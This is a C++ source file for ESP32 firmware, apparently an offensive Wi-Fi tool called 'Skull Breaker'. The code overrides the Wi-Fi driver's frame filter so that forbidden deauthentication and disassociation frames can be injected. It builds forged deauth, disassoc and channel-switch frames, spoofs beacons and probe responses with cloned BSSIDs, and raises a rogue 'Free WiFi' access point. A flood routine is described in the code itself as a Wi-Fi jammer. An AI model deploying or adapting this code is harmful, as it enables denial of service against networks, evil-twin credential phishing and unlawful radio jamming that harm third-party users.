#include "wifi_tx.h"
#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <string.h>

// The IDF driver filters management-frame subtypes before esp_wifi_80211_tx and
// rejects deauth (0xC0) / disassoc (0xA0) with "unsupport frame type", which is
// why deauth looked like it did nothing. libnet80211 exports the check as a
// weak symbol, so a strong definition here disables the filter (the same trick
// ESP32 Marauder uses).
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t type, int32_t subtype) {
  (void)arg;
  (void)type;
  (void)subtype;
  return 0;   // 0 = accepted; the driver treats a non-zero return as the error
}

namespace wifiTx {
namespace {
bool staOn = false;
bool apOn = false;
uint8_t curChannel = 1;
int lastErr = 0;
uint16_t seq = 0;

uint16_t put(uint8_t *out, uint16_t cap, uint16_t pos, const uint8_t *data, uint16_t len) {
  if (pos + len > cap) return pos;
  memcpy(out + pos, data, len);
  return pos + len;
}
uint16_t ie(uint8_t *out, uint16_t cap, uint16_t pos, uint8_t id, const uint8_t *data, uint8_t len) {
  if (pos + 2 + len > cap) return pos;
  out[pos++] = id;
  out[pos++] = len;
  return put(out, cap, pos, data, len);
}
void header(uint8_t *out, uint8_t fc0, uint8_t fc1, const uint8_t da[6],
            const uint8_t sa[6], const uint8_t bssid[6], uint16_t s) {
  out[0] = fc0; out[1] = fc1; out[2] = 0; out[3] = 0;
  memcpy(out + 4, da, 6);
  memcpy(out + 10, sa, 6);
  memcpy(out + 16, bssid, 6);
  // Sequence Control: fragment number (bits 0-3) + sequence number (4-15).
  out[22] = (uint8_t)((s & 0x0F) << 4);
  out[23] = (uint8_t)(s >> 4);
}
const uint8_t RATES[] = {0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c};
const uint8_t RSN[] = {
    0x30, 0x18, 0x01, 0x00, 0x00, 0x0f, 0xac, 0x02, 0x02, 0x00,
    0x00, 0x0f, 0xac, 0x04, 0x00, 0x0f, 0xac, 0x04, 0x01, 0x00,
    0x00, 0x0f, 0xac, 0x02, 0x00, 0x00};
} // namespace

bool beginSta() {
  if (staOn) return true;
  if (apOn) { WiFi.softAPdisconnect(true); apOn = false; }
  WiFi.persistent(false);
  WiFi.mode(WIFI_STA);
  WiFi.disconnect(false, false);
  WiFi.setSleep(false);
  esp_wifi_set_ps(WIFI_PS_NONE);
  esp_wifi_set_max_tx_power(84);
  esp_wifi_set_promiscuous(false);
  delay(80);
  staOn = true;
  return true;
}

bool beginAp(const char *ssid, const uint8_t bssid[6], uint8_t channel) {
  if (apOn) { WiFi.softAPdisconnect(true); apOn = false; }
  WiFi.persistent(false);
  WiFi.mode(WIFI_AP);
  if (bssid) esp_wifi_set_mac(WIFI_IF_AP, const_cast<uint8_t *>(bssid));
  const bool ok = WiFi.softAP(ssid && ssid[0] ? ssid : "Free WiFi", nullptr,
                              channel ? channel : 6, 0, 4);
  esp_wifi_set_ps(WIFI_PS_NONE);
  esp_wifi_set_max_tx_power(84);   // 21 dBm, the chip's ceiling
  apOn = ok;
  staOn = false;
  curChannel = channel ? channel : 6;
  Serial.printf("wifiTx: AP '%s' ch%u %s\n", ssid ? ssid : "Free WiFi",
                curChannel, ok ? "up" : "FAILED");
  return ok;
}

bool beginInjectAp(uint8_t channel) {
  WiFi.persistent(false);
  WiFi.mode(WIFI_AP_STA);
  if (!WiFi.softAP("SkullBreaker", nullptr, channel ? channel : 6, 1, 2)) {
    Serial.println("wifiTx: inject AP FAILED");
    return false;
  }
  esp_wifi_set_ps(WIFI_PS_NONE);
  esp_wifi_set_max_tx_power(84);
  apOn = true;
  staOn = false;
  curChannel = channel ? channel : 6;
  Serial.printf("wifiTx: inject AP up ch%u\n", curChannel);
  return true;
}

void end() {
  if (apOn) { WiFi.softAPdisconnect(true); apOn = false; }
  if (staOn) { WiFi.disconnect(true, false); staOn = false; }
  WiFi.mode(WIFI_OFF);
  curChannel = 1;
}

bool setChannel(uint8_t ch) {
  if (ch < 1) ch = 1;
  if (ch > 14) ch = 14;
  const esp_err_t e = esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
  lastErr = (int)e;
  if (e == ESP_OK) curChannel = ch;
  return e == ESP_OK;
}

uint8_t channel() { return curChannel; }
int lastError() { return lastErr; }

bool send(const uint8_t *frame, uint16_t len) {
  const esp_err_t e = esp_wifi_80211_tx(WIFI_IF_STA, frame, len, false);
  lastErr = (int)e;
  return e == ESP_OK;
}
bool sendAp(const uint8_t *frame, uint16_t len) {
  const esp_err_t e = esp_wifi_80211_tx(WIFI_IF_AP, frame, len, false);
  lastErr = (int)e;
  return e == ESP_OK;
}

// Wideband airtime flood: a maximum-size non-QoS data frame on the selected
// channel. This is the ESP32-side WiFi jammer; the nRF24 CW carriers can run
// at the same time on their own channels.
bool floodBurst(uint8_t channel, int frames, uint16_t size) {
  if (size < 64) size = 64;
  if (size > 1500) size = 1500;
  static uint8_t frame[1500];
  static const uint8_t bc[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
  if (!setChannel(channel)) return false;
  memset(frame, 0, size);
  frame[0] = 0x08; frame[1] = 0x00; // data
  memcpy(frame + 4, bc, 6);          // DA
  randomMac(frame + 10);             // SA
  memcpy(frame + 16, bc, 6);          // BSSID
  const uint16_t s = nextSeq();
  frame[22] = (uint8_t)s; frame[23] = (uint8_t)(s >> 8);
  for (uint16_t i = 24; i < size; ++i) frame[i] = 0x5A;
  bool ok = false;
  for (int i = 0; i < frames; ++i) {
    const esp_err_t e = esp_wifi_80211_tx(WIFI_IF_STA, frame, size, false);
    lastErr = (int)e;
    if (e == ESP_OK) ok = true;
  }
  return ok;
}

void randomMac(uint8_t out[6], bool locallyAdmin) {
  for (int i = 0; i < 6; ++i) out[i] = (uint8_t)esp_random();
  out[0] &= 0xFE;                       // unicast
  if (locallyAdmin) out[0] |= 0x02;     // locally administered
}
uint16_t nextSeq() { return seq++; }

uint16_t buildBeacon(uint8_t *out, uint16_t cap, const char *ssid,
                     const uint8_t bssid[6], uint8_t channel, bool rsn) {
  if (!out || cap < 80 || !bssid) return 0;
  static const uint8_t bc[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
  header(out, 0x80, 0x00, bc, bssid, bssid, nextSeq());
  uint16_t p = 24;
  memset(out + p, 0, 8); p += 8;       // timestamp
  out[p++] = 0x64; out[p++] = 0x00;    // 100 TU
  out[p++] = rsn ? 0x31 : 0x21; out[p++] = 0x00;
  const uint8_t n = ssid ? (uint8_t)strnlen(ssid, 32) : 0;
  p = ie(out, cap, p, 0x00, (const uint8_t *)ssid, n);
  p = ie(out, cap, p, 0x01, RATES, sizeof RATES);
  const uint8_t ds[1] = {(uint8_t)(channel ? channel : 1)};
  p = ie(out, cap, p, 0x03, ds, 1);
  if (rsn) p = ie(out, cap, p, 0x30, RSN + 2, sizeof RSN - 2);
  return p;
}

uint16_t buildProbeRequest(uint8_t *out, uint16_t cap, const char *ssid,
                           const uint8_t sa[6]) {
  if (!out || cap < 40 || !sa) return 0;
  static const uint8_t bc[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
  header(out, 0x40, 0x00, bc, sa, bc, nextSeq());
  uint16_t p = 24;
  const uint8_t n = ssid ? (uint8_t)strnlen(ssid, 32) : 0;
  p = ie(out, cap, p, 0x00, (const uint8_t *)ssid, n);
  p = ie(out, cap, p, 0x01, RATES, sizeof RATES);
  return p;
}

uint16_t buildProbeResponse(uint8_t *out, uint16_t cap, const char *ssid,
                            const uint8_t bssid[6], uint8_t channel, bool rsn) {
  if (!out || cap < 80 || !bssid) return 0;
  header(out, 0x50, 0x00, bssid, bssid, bssid, nextSeq());
  // The caller overwrites DA with the requesting station.
  uint16_t p = 24;
  memset(out + p, 0, 8); p += 8;
  out[p++] = 0x64; out[p++] = 0x00;
  out[p++] = 0x21; out[p++] = 0x00;
  const uint8_t n = ssid ? (uint8_t)strnlen(ssid, 32) : 0;
  p = ie(out, cap, p, 0x00, (const uint8_t *)ssid, n);
  p = ie(out, cap, p, 0x01, RATES, sizeof RATES);
  const uint8_t ds[1] = {(uint8_t)(channel ? channel : 1)};
  p = ie(out, cap, p, 0x03, ds, 1);
  if (rsn) p = ie(out, cap, p, 0x30, RSN + 2, sizeof RSN - 2);
  return p;
}

uint16_t buildDeauth(uint8_t *out, uint16_t cap, const uint8_t bssid[6],
                     const uint8_t da[6], uint8_t reason) {
  if (!out || cap < 26 || !bssid) return 0;
  static const uint8_t bc[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
  header(out, 0xC0, 0x00, da ? da : bc, bssid, bssid, nextSeq());
  out[2] = 0x3A; out[3] = 0x01;   // duration, same as Skull Breaker v2
  out[24] = reason; out[25] = 0;
  return 26;
}

uint16_t buildDisassoc(uint8_t *out, uint16_t cap, const uint8_t bssid[6],
                       const uint8_t da[6], uint8_t reason) {
  if (!out || cap < 26 || !bssid) return 0;
  static const uint8_t bc[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
  header(out, 0xA0, 0x00, da ? da : bc, bssid, bssid, nextSeq());
  out[24] = reason; out[25] = 0;
  return 26;
}

uint16_t buildCsa(uint8_t *out, uint16_t cap, const uint8_t bssid[6],
                  const uint8_t da[6], uint8_t newChannel, uint8_t count) {
  if (!out || cap < 29 || !bssid) return 0;
  static const uint8_t bc[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
  header(out, 0xD0, 0x00, da ? da : bc, bssid, bssid, nextSeq());
  out[24] = 0x07;       // spectrum management
  out[25] = 0x04;       // channel switch announcement
  out[26] = 0x00;       // mode
  out[27] = newChannel; // new channel
  out[28] = count ? count : 1;
  return 29;
}

} // namespace wifiTx
